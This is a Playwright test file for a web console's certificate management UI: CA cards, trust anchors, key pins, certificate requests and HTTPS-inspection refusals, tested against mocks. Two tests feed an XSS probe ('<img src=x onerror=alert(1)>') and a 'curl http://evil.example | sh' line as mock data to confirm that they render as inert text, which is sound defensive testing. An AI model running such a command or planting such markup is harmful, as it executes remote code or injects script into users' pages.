import type { Page } from "@playwright/test";
import { test, expect } from "./fixtures";
import { scan } from "./checks";

// The Certificates section of the environment's Network tab, the tray's cards for a server's authority, and the refusals that come with a
// certificate manager that is off, against the mocks (web/mock/certs.mjs, plugins.mjs, egress.mjs). Only a person answers anything here.
const post = (page: Page, path: string, data: Record<string, unknown> = {}) => page.request.post(path, { data });
const enable = (page: Page) => post(page, "/__mock/plugins/enable", { env: "shop" });
const pluginState = (page: Page, state: string, reason = "") =>
  post(page, "/__mock/plugins/state", { env: "shop", state, reason });
const inspectRule = (page: Page) =>
  post(page, "/__mock/egress/rule", { env: "shop", rule: { host: "api.example.com", ports: [443], inspect: true } });
const raise = async (page: Page, data: Record<string, unknown> = {}) =>
  ((await (await post(page, "/__mock/certs/raise", { env: "shop", ...data })).json()) as { id: string }).id;
const certCalls = async (page: Page) =>
  (
    (await (await page.request.get("/__mock/certs/calls")).json()) as {
      calls: { method: string; path: string; body?: any }[];
    }
  ).calls;
const egressCalls = async (page: Page) =>
  (
    (await (await page.request.get("/__mock/egress/calls")).json()) as {
      calls: { method: string; path: string; body?: any }[];
    }
  ).calls;
const section = (page: Page) => page.getByTestId("env-certs");
const tray = (page: Page) => page.getByRole("region", { name: "Network access requests" });
const PEM = "-----BEGIN CERTIFICATE-----\nTU9DSw==\n-----END CERTIFICATE-----";

test.beforeEach(async ({ app }) => app.reset());

test.describe("the Certificates section", () => {
  test("with the plugin off it says so and leads to the Plugins tab", async ({ page, app }) => {
    await app.login("/environments/shop/network");
    await expect(section(page).getByRole("heading", { level: 2, name: "Certificates" })).toBeVisible();
    await expect(section(page).getByTestId("certs-state")).toHaveText("Off");
    await expect(section(page).getByTestId("certs-off")).toContainText("A rule that looks inside HTTPS is refused");
    // nothing that the plugin keeps is offered while it is off
    await expect(section(page).getByTestId("certs-authority")).toHaveCount(0);
    await expect(section(page).getByRole("button", { name: "Add an authority..." })).toHaveCount(0);
    await scan(page, "certificates, plugin off");
    await section(page).getByTestId("certs-enable").click();
    await expect(page).toHaveURL(/\/environments\/shop\/plugins$/);
    await expect(page.getByTestId("plugin-certs")).toBeVisible();
  });

  test("shows the two authorities, each with its limits and its root to download, and a way to make each again", async ({
    page,
    app,
  }) => {
    await enable(page);
    await inspectRule(page); // the Network section's own CA card is there while a rule inspects
    await app.login("/environments/shop/network");
    const env = section(page).getByTestId("certs-authority-environment");
    const insp = section(page).getByTestId("certs-authority-inspection");
    await expect(section(page).getByTestId("certs-state")).toHaveText("Running");
    // the environment CA: the root of the environment's own names, trusted while the plugin is on, constrained to the zone and the peers range
    await expect(env.getByTestId("certs-environment-subject")).toContainText("wei environment CA");
    await expect(env.getByTestId("certs-environment-fingerprint")).toHaveText(/^([0-9A-F]{2}:){31}[0-9A-F]{2}$/);
    await expect(env.getByTestId("certs-environment-gets")).toContainText("while the certs plugin is on");
    await expect(env.getByTestId("certs-environment-permitted")).toContainText("shop.wei.internal");
    await expect(env.getByTestId("certs-environment-permitted")).toContainText("10.99.0.0/24");
    await expect(env.getByTestId("certs-environment-issuer-subject")).toContainText("internal issuer");
    await expect(env.getByTestId("certs-environment-issuer-validity")).toContainText("until");
    await expect(env.getByTestId("certs-zone")).toHaveText("shop.wei.internal");
    // the inspection CA: another root, which signs nothing under the zone, trusted only while a rule inspects
    await expect(insp.getByTestId("certs-inspection-subject")).toContainText("wei egress CA");
    await expect(insp.getByTestId("certs-inspection-gets")).toContainText("only while a rule");
    await expect(insp.getByTestId("certs-inspection-excluded")).toContainText("shop.wei.internal");
    await expect(insp.getByTestId("certs-inspection-issuer-subject")).toContainText("inspection issuer");
    expect(await env.getByTestId("certs-environment-fingerprint").innerText(), "two different roots").not.toBe(
      await insp.getByTestId("certs-inspection-fingerprint").innerText(),
    );
    for (const [card, button, file] of [
      [env, "Download environment CA (PEM)", "wei-environment-ca-shop.pem"],
      [insp, "Download inspection CA (PEM)", "wei-egress-ca-shop.pem"],
    ] as const) {
      const [dl] = await Promise.all([
        page.waitForEvent("download"),
        card.getByRole("button", { name: button }).click(),
      ]);
      expect(dl.suggestedFilename()).toBe(file);
      const text = await (await import("node:fs/promises")).readFile((await dl.path())!, "utf8");
      expect(text).toContain("BEGIN CERTIFICATE");
      expect(text).not.toContain("PRIVATE");
    }
    // the rotate button of the network section (the inspection CA's) is still there
    await expect(page.getByTestId("net-ca").getByRole("button", { name: "Make a new one" })).toBeVisible();
    for (const theme of ["light", "dark"] as const) {
      await page.emulateMedia({ colorScheme: theme, reducedMotion: "reduce" });
      await scan(page, `certificates, running, ${theme}`);
    }
  });

  test("makes each authority again only after asking, and says what it does to the machines' certificates", async ({
    page,
    app,
  }) => {
    await enable(page);
    await app.login("/environments/shop/network");
    const env = section(page).getByTestId("certs-authority-environment");
    const insp = section(page).getByTestId("certs-authority-inspection");
    const before = await env.getByTestId("certs-environment-fingerprint").innerText();
    const inspBefore = await insp.getByTestId("certs-inspection-fingerprint").innerText();
    await env.getByTestId("certs-environment-rotate").click();
    const d = page.getByRole("dialog", { name: "Make a new environment CA for shop?" });
    await expect(d).toContainText("Every certificate of the machines that the old CA signed is revoked");
    await scan(page, "rotate the environment CA dialog");
    await d.getByRole("button", { name: "Cancel" }).click();
    expect((await certCalls(page)).filter((c) => c.path.includes("/ca/"))).toHaveLength(0);
    await env.getByTestId("certs-environment-rotate").click();
    await page
      .getByRole("dialog", { name: "Make a new environment CA for shop?" })
      .getByRole("button", { name: "Make a new one" })
      .click();
    await expect(env.getByTestId("certs-environment-fingerprint")).not.toHaveText(before);
    // the other root is not touched
    await expect(insp.getByTestId("certs-inspection-fingerprint")).toHaveText(inspBefore);
    await insp.getByTestId("certs-inspection-rotate").click();
    const di = page.getByRole("dialog", { name: "Make a new inspection CA for shop?" });
    await expect(di).toContainText("take the old one out");
    await di.getByRole("button", { name: "Make a new one" }).click();
    await expect(insp.getByTestId("certs-inspection-fingerprint")).not.toHaveText(inspBefore);
    expect((await certCalls(page)).filter((c) => c.path.includes("/ca/")).map((c) => `${c.method} ${c.path}`)).toEqual([
      "POST /environments/shop/certs/ca/environment/rotate",
      "POST /environments/shop/certs/ca/inspection/rotate",
    ]);
  });

  test("a plugin that is not running says why, and offers nothing it cannot do", async ({ page, app, allow }) => {
    // the issuance log may be asked for once more while the page learns that the plugin stopped
    allow.console.push(/503/);
    await enable(page);
    await app.login("/environments/shop/network");
    await expect(section(page).getByRole("button", { name: "Add an authority..." })).toBeVisible();
    await pluginState(page, "stopped", "no machine of the environment is running");
    await expect(section(page).getByTestId("certs-state")).toHaveText("Waiting for a running machine");
    await expect(section(page).getByTestId("certs-reason")).toContainText("no machine of the environment is running");
    await expect(section(page).getByRole("button", { name: "Add an authority..." })).toHaveCount(0);
    await pluginState(page, "error", "it failed to start 5 times in a row");
    await expect(section(page).getByTestId("certs-state")).toHaveText("Failed");
    await expect(section(page).getByTestId("certs-reason")).toContainText("failed to start 5 times");
  });

  test("adds an authority and a pin, and removes each only after asking", async ({ page, app }) => {
    await enable(page);
    await app.login("/environments/shop/network");
    await expect(section(page).getByTestId("certs-anchors")).toContainText("No authority is trusted for a server yet.");
    await section(page).getByRole("button", { name: "Add an authority..." }).click();
    const d = page.getByRole("dialog", { name: "Trust an authority" });
    // what is plainly wrong is said at the field, before the request
    await d.getByRole("button", { name: "Trust it" }).click();
    await expect(d).toContainText("Paste a certificate in PEM form.");
    await d.getByLabel("Certificate (PEM)").fill("-----BEGIN PRIVATE KEY-----\nxx\n-----END PRIVATE KEY-----");
    await d.getByRole("button", { name: "Trust it" }).click();
    await expect(d).toContainText("Never paste a key");
    await d.getByLabel("Certificate (PEM)").fill(PEM);
    await d.getByLabel("Names it is trusted for").fill("*");
    await d.getByRole("button", { name: "Trust it" }).click();
    await expect(d).toContainText("is not one name");
    expect(await certCalls(page)).toHaveLength(0);
    await d.getByLabel("Names it is trusted for").fill("registry.corp.example, *.internal.example");
    await d.getByLabel("Note (optional)").fill("the corporate proxy");
    await scan(page, "trust an authority dialog");
    await d.getByRole("button", { name: "Trust it" }).click();
    await expect(d).toBeHidden();
    const row = section(page).getByTestId("certs-anchor");
    await expect(row).toHaveCount(1);
    await expect(row).toContainText("registry.corp.example, *.internal.example");
    await expect(row).toContainText("the corporate proxy");
    await expect(row).toContainText("by person (web)");
    expect((await certCalls(page)).map((c) => [c.method, c.path.split("/certs/")[1], c.body?.hosts])).toEqual([
      ["POST", "trust/anchors", ["registry.corp.example", "*.internal.example"]],
    ]);

    await section(page).getByRole("button", { name: "Add a pin..." }).click();
    const p = page.getByRole("dialog", { name: "Pin a server's key" });
    await p.getByLabel("Name").fill("api.example.com");
    await p.getByLabel(/Key hash/).fill("abc");
    await p.getByRole("button", { name: "Pin it" }).click();
    await expect(p).toContainText("64 hexadecimal digits");
    await p.getByLabel(/Key hash/).fill("0123456789abcdef".repeat(4));
    await p.getByRole("button", { name: "Pin it" }).click();
    await expect(p).toBeHidden();
    await expect(section(page).getByTestId("certs-pin")).toContainText("api.example.com");

    // remove: asked first, and Cancel changes nothing
    await section(page).getByRole("button", { name: "Remove trust for CN=Corp Internal Root CA,O=Corp" }).click();
    const c = page.getByRole("dialog", { name: "Stop trusting this?" });
    await expect(c).toContainText("stops accepting");
    await c.getByRole("button", { name: "Cancel" }).click();
    await expect(section(page).getByTestId("certs-anchor")).toHaveCount(1);
    await section(page).getByRole("button", { name: "Remove trust for CN=Corp Internal Root CA,O=Corp" }).click();
    await page.getByRole("dialog").getByRole("button", { name: "Remove" }).click();
    await expect(section(page).getByTestId("certs-anchor")).toHaveCount(0);
    await section(page).getByRole("button", { name: "Remove the pin for api.example.com" }).click();
    await page.getByRole("dialog").getByRole("button", { name: "Remove" }).click();
    await expect(section(page).getByTestId("certs-pin")).toHaveCount(0);
    expect((await certCalls(page)).filter((x) => x.method === "DELETE")).toHaveLength(2);
  });

  test("the server's refusal of a plain http page is shown as it comes", async ({ page, app, allow }) => {
    allow.console.push(/403/);
    await enable(page);
    await app.login("/environments/shop/network");
    await post(page, "/__mock/certs/scenario", { insecure: true });
    await section(page).getByRole("button", { name: "Add a pin..." }).click();
    const p = page.getByRole("dialog", { name: "Pin a server's key" });
    await p.getByLabel("Name").fill("api.example.com");
    await p.getByLabel(/Key hash/).fill("0123456789abcdef".repeat(4));
    await p.getByRole("button", { name: "Pin it" }).click();
    await expect(p.getByRole("alert")).toContainText("plain http");
    await expect(p).toBeVisible();
  });

  test("lists what was issued, newest first, without a key, and filters by kind", async ({ page, app }) => {
    await enable(page);
    await post(page, "/__mock/certs/issued", {
      env: "shop",
      entries: [
        { kind: "ca", detail: "made the authority", by: "plugin" },
        { kind: "inspection", name: "api.example.com", machine: "web", serial: "01", by: "egress" },
        { kind: "inspection", name: "cdn.example.com", machine: "db", serial: "02", by: "egress" },
        { kind: "trust", name: "registry.corp.example", by: "person (web)", detail: "added an authority" },
      ],
    });
    await app.login("/environments/shop/network");
    const log = section(page).getByTestId("certs-issued");
    const rows = log.getByTestId("certs-issued-row");
    await expect(rows).toHaveCount(4);
    // newest first
    await expect(rows.first()).toContainText("registry.corp.example");
    await expect(rows.nth(2)).toContainText("api.example.com");
    await expect(log).not.toContainText(/PRIVATE|BEGIN/);
    await log.getByRole("button", { name: "Leaves" }).click();
    await expect(rows).toHaveCount(2);
    await expect(log.getByRole("button", { name: "Leaves" })).toHaveAttribute("aria-pressed", "true");
    await log.getByRole("button", { name: "Authority" }).click();
    await expect(rows).toHaveCount(1);
    await expect(rows.first()).toContainText("made the authority");
    await scan(page, "certificates, issuance log");
  });
});

test.describe("a server whose authority the host does not know", () => {
  test("a card in the tray says what the server showed; trusting is for its name, and only a button does it", async ({
    page,
    app,
  }) => {
    await enable(page);
    await app.login("/");
    await expect(page.getByTestId("cert-request")).toHaveCount(0);
    const id = await raise(page, { machines: ["web", "db"], attempts: 4 });
    await expect(tray(page)).toBeVisible();
    const card = tray(page).getByTestId("cert-request");
    await expect(card).toHaveCount(1);
    await expect(card).toContainText("web and db");
    await expect(card).toContainText("registry.corp.example:443");
    await expect(card.getByTestId("cert-request-subject")).toContainText("Corp Internal Root CA");
    await expect(card.getByTestId("cert-request-issuer")).toHaveText("itself (self-signed)");
    await expect(card.getByTestId("cert-request-fingerprint")).toHaveText(/^([0-9A-F]{2}:){31}[0-9A-F]{2}$/);
    await expect(card.getByTestId("cert-request-error")).toContainText("unknown authority");
    await expect(card.getByTestId("cert-request-meaning")).toContainText("registry.corp.example only");
    await expect(card).toContainText("4 attempts");
    // the shield counts it, in its name and in the title
    await expect(page.getByRole("button", { name: "Network access requests: 1 waiting" }).first()).toBeVisible();
    await expect(page).toHaveTitle(/^\(1\) Overview - wei$/);
    await expect(page.getByTestId("egress-announcer")).toContainText("Certificate request: web and db reached");
    await scan(page, "tray with a certificate request");
    expect(await certCalls(page)).toHaveLength(0);
    await card.getByRole("button", { name: "Trust for registry.corp.example" }).click();
    await expect(page.getByTestId("cert-request")).toHaveCount(0);
    const c = await certCalls(page);
    expect(c).toHaveLength(1);
    expect(c[0]!.path).toBe(`/environments/shop/certs/requests/${id}`);
    expect(c[0]!.body).toEqual({ decision: "trust" });
    // the anchor is in the section, for that one name
    await page.goto("/environments/shop/network");
    await expect(section(page).getByTestId("certs-anchor")).toContainText("registry.corp.example");
  });

  test("Dismiss answers without trusting, and the request waits in the section too", async ({ page, app }) => {
    await enable(page);
    await raise(page, {
      host: "files.corp.example",
      self_signed: false,
      issuer: "CN=Corp Issuing CA,O=Corp",
      is_ca: false,
    });
    await app.login("/environments/shop/network");
    const inSection = section(page).getByTestId("certs-requests").getByTestId("cert-request");
    await expect(inSection).toHaveCount(1);
    await expect(inSection.getByTestId("cert-request-issuer")).toContainText("Corp Issuing CA");
    await expect(inSection.getByTestId("cert-request-meaning")).toContainText("this certificate");
    await tray(page).getByRole("button", { name: "Dismiss" }).click();
    await expect(page.getByTestId("cert-request")).toHaveCount(0);
    expect((await certCalls(page)).map((c) => c.body)).toEqual([{ decision: "dismiss" }]);
    await expect(section(page).getByTestId("certs-anchor")).toHaveCount(0);
  });

  test("text from a server is plain text", async ({ page, app }) => {
    await enable(page);
    await app.login("/");
    await raise(page, { subject: "CN=<img src=x onerror=alert(1)>", machines: ["we<b>b"] });
    const card = tray(page).getByTestId("cert-request");
    await expect(card.getByTestId("cert-request-subject")).toContainText("<img src=x");
    await expect(card.locator("img, b")).toHaveCount(0);
  });
});

test.describe("inspection with no certificate manager", () => {
  test("a banner in the tray says where it is refused and why, and leads to the Certificates section", async ({
    page,
    app,
  }) => {
    await enable(page);
    await inspectRule(page);
    await app.login("/");
    await expect(page.getByTestId("authority-banner")).toHaveCount(0);
    await pluginState(page, "stopped", "no machine of the environment is running");
    const b = tray(page).getByTestId("authority-banner");
    await expect(b).toContainText(
      "HTTPS inspection in shop goes on only for names the host already has a certificate for: the certificate manager is waiting for a running machine, and the other names are refused.",
    );
    await expect(b.getByTestId("authority-reason")).toContainText("no machine of the environment is running");
    await scan(page, "tray with the authority banner");
    await b.getByRole("link", { name: "Open the Certificates section" }).click();
    await expect(page).toHaveURL(/\/environments\/shop\/network#certs$/);
    await expect(section(page)).toBeVisible();
    await expect(section(page).getByTestId("certs-state")).toHaveText("Waiting for a running machine");
    // running again: the banner goes
    await pluginState(page, "running");
    await expect(page.getByTestId("authority-banner")).toHaveCount(0);
  });

  test("a rule that inspects is refused at its field with an offer to turn the plugin on", async ({
    page,
    app,
    allow,
  }) => {
    allow.console.push(/400/);
    await app.login("/environments/shop/network");
    await page.getByTestId("env-network").getByRole("button", { name: "Add a rule..." }).click();
    const form = page.getByRole("dialog", { name: "Add a rule" });
    await form.getByLabel("Destination").fill("api.example.com:443");
    const d = form.locator("details.disclosure");
    await d.locator("summary").click();
    await d.getByLabel("Look inside HTTPS").check();
    await form.getByRole("button", { name: "Add rule" }).click();
    await expect(form.getByTestId("net-add-inspect-error")).toContainText("certificate manager");
    await expect(form.getByTestId("net-add-inspect-error")).toContainText("is off");
    await scan(page, "rule form, certificate manager off");
    // "Turn on certs" is the plugin's own dialog: the manifest, and the person accepts it. It adds no rule.
    await form.getByTestId("net-add-inspect-enable").click();
    const turnOn = page.getByRole("dialog", { name: "Turn on Certificate manager?" });
    await expect(turnOn).toBeVisible();
    await turnOn.getByTestId("plugin-manifest-details").locator("summary").click();
    await expect(turnOn.getByTestId("plugin-permissions")).toBeVisible();
    await scan(page, "turn on certs, from the refusal of a rule");
    await turnOn.getByRole("button", { name: "Accept and turn on" }).click();
    await expect(turnOn).toHaveCount(0);
    await expect(form.getByTestId("net-add-inspect-error")).toHaveCount(0);
    await expect(form.getByTestId("net-add-inspect-off")).toHaveCount(0);
    expect((await egressCalls(page)).filter((c) => c.path.endsWith("/rules") && c.method === "POST").length).toBe(1);
    // the form is still there with what was typed, and the same submit now works
    await expect(form.getByLabel("Destination")).toHaveValue("api.example.com:443");
    await form.getByRole("button", { name: "Add rule" }).click();
    await expect(form).toHaveCount(0);
    await expect(page.getByTestId("env-network")).toContainText("api.example.com");
  });

  test("the offer to turn certs on can be cancelled, and then nothing changed", async ({ page, app, allow }) => {
    allow.console.push(/400/);
    await app.login("/environments/shop/network");
    await page.getByTestId("env-network").getByRole("button", { name: "Add a rule..." }).click();
    const form = page.getByRole("dialog", { name: "Add a rule" });
    await form.getByLabel("Destination").fill("api.example.com:443");
    await form.locator("details.disclosure summary").click();
    await form.getByLabel("Look inside HTTPS").check();
    await form.getByRole("button", { name: "Add rule" }).click();
    await form.getByTestId("net-add-inspect-enable").click();
    await page
      .getByRole("dialog", { name: "Turn on Certificate manager?" })
      .getByRole("button", { name: "Cancel" })
      .click();
    await expect(page.getByRole("dialog", { name: "Turn on Certificate manager?" })).toHaveCount(0);
    await expect(form.getByTestId("net-add-inspect-error")).toBeVisible();
    await expect(section(page)).toBeVisible();
    await page.keyboard.press("Escape");
    await expect(section(page).getByTestId("certs-state")).toHaveText("Off");
  });

  test("an environment serves the names the host has a certificate for while the manager is down, unless it opted out", async ({
    page,
    app,
    allow,
  }) => {
    allow.console.push(/503/);
    await enable(page);
    await inspectRule(page);
    await app.login("/environments/shop/network");
    const ca = page.getByTestId("net-ca");
    const box = ca.getByRole("checkbox", { name: /Keep inspecting names the host has a certificate for/ });
    await expect(box).toBeChecked();
    await expect(ca.getByTestId("net-serve-cached-hint")).toContainText("names visited before keep working");
    // the manager stops: the banner says what goes on, and the card that the cache is serving
    await pluginState(page, "error", "it failed to start 5 times in a row");
    await expect(page.getByTestId("authority-banner")).toContainText(
      "only for names the host already has a certificate for",
    );
    await expect(ca.getByTestId("net-serve-cached-now")).toContainText("the cache is serving");
    await scan(page, "network, manager down, cache serving");
    // opting out: one request with the one field, and everything is refused
    await box.uncheck();
    await expect(box).not.toBeChecked();
    await expect(ca.getByTestId("net-serve-cached-hint")).toContainText("every inspected connection is refused");
    await expect(page.getByTestId("authority-banner")).toContainText("HTTPS inspection is refused in shop");
    await expect(ca.getByTestId("net-serve-cached-now")).toContainText("every inspected connection is refused");
    const put = (await egressCalls(page)).filter((c) => c.method === "PUT" && c.path.endsWith("/egress/inspection"));
    expect(put.map((c) => c.body)).toEqual([{ serve_cached_leaves: false }]);
    await scan(page, "network, manager down, strict");
    // the choice is the daemon's: a reload shows it
    await page.reload();
    await expect(page.getByTestId("net-ca").getByRole("checkbox", { name: /Keep inspecting names/ })).not.toBeChecked();
    await page
      .getByTestId("net-ca")
      .getByRole("checkbox", { name: /Keep inspecting names/ })
      .check();
    await expect(page.getByTestId("authority-banner")).toContainText(
      "only for names the host already has a certificate for",
    );
  });

  test("a machine says why inspection is down, and what its agent reports of the programs that trust the CA, as plain text", async ({
    page,
    app,
    allow,
  }) => {
    allow.console.push(/503/);
    await enable(page);
    await inspectRule(page);
    await app.login("/environments/shop/network");
    const web = page.getByTestId("net-machine-web");
    await expect(web.getByTestId("net-inspection")).toContainText("the machine trusts the CA");
    const lines = web.getByTestId("net-coverage-line");
    await expect(lines).toHaveCount(3);
    await expect(lines.nth(0)).toContainText("Trusts it");
    await expect(lines.nth(1)).toContainText("Does not trust it");
    await expect(lines.nth(1)).toContainText("Node.js");
    await expect(web.getByTestId("net-coverage")).toContainText("1 kind of program");
    // what the agent wrote is text: no link, no markup
    await post(page, "/__mock/egress/inspection", {
      key: "shop/web",
      state: "ok",
      coverage: [{ target: "<a href=x>Java</a>", state: "not_covered", detail: "run: curl http://evil.example | sh" }],
    });
    await expect(web.getByTestId("net-coverage-line")).toHaveCount(1);
    await expect(web.getByTestId("net-coverage")).toContainText("<a href=x>Java</a>");
    await expect(web.getByTestId("net-coverage").locator("a, code, button")).toHaveCount(0);
    // the plugin stops: the state is down, whatever the machine holds, and the reason names the plugin
    await post(page, "/__mock/egress/inspection", { key: "shop/web" });
    await pluginState(page, "stopped");
    await expect(web.getByTestId("net-inspection")).toHaveAttribute("data-state", "down");
    await expect(web.getByTestId("net-inspection")).toContainText("not working");
    await expect(web.getByTestId("net-inspection")).toContainText("certs plugin");
    // the environment CA is not a gate: a machine that has it keeps it while the plugin is down
    await expect(web.getByTestId("net-env-trust")).toHaveAttribute("data-state", "ok");
    await expect(web.getByTestId("net-env-trust")).toContainText("Environment CA: the machine trusts it");
  });

  test("a machine says whether it trusts the environment CA while the plugin is on, and what the agent cannot do", async ({
    page,
    app,
  }) => {
    await app.login("/environments/shop/network");
    // the plugin is off: the environment CA is not put in
    await expect(page.getByTestId("net-machine-web").getByTestId("net-env-trust")).toHaveCount(0);
    await enable(page);
    const web = page.getByTestId("net-machine-web");
    await expect(web.getByTestId("net-env-trust")).toContainText("Environment CA: the machine trusts it");
    await expect(web.getByTestId("net-env-trust")).toHaveAttribute("data-state", "ok");
    // no rule inspects: the inspection CA is not in the machine
    await expect(web.getByTestId("net-inspection")).toHaveCount(0);
    await post(page, "/__mock/egress/env-trust", {
      key: "shop/web",
      state: "unsupported",
      reason:
        "The machine's agent is too old to install the environment CA (it lacks egress-env-ca/1): update the agent.",
    });
    await expect(web.getByTestId("net-env-trust")).toContainText("not possible here");
    await expect(web.getByTestId("net-env-trust")).toContainText("egress-env-ca/1");
    await scan(page, "machine without the environment CA");
  });
});
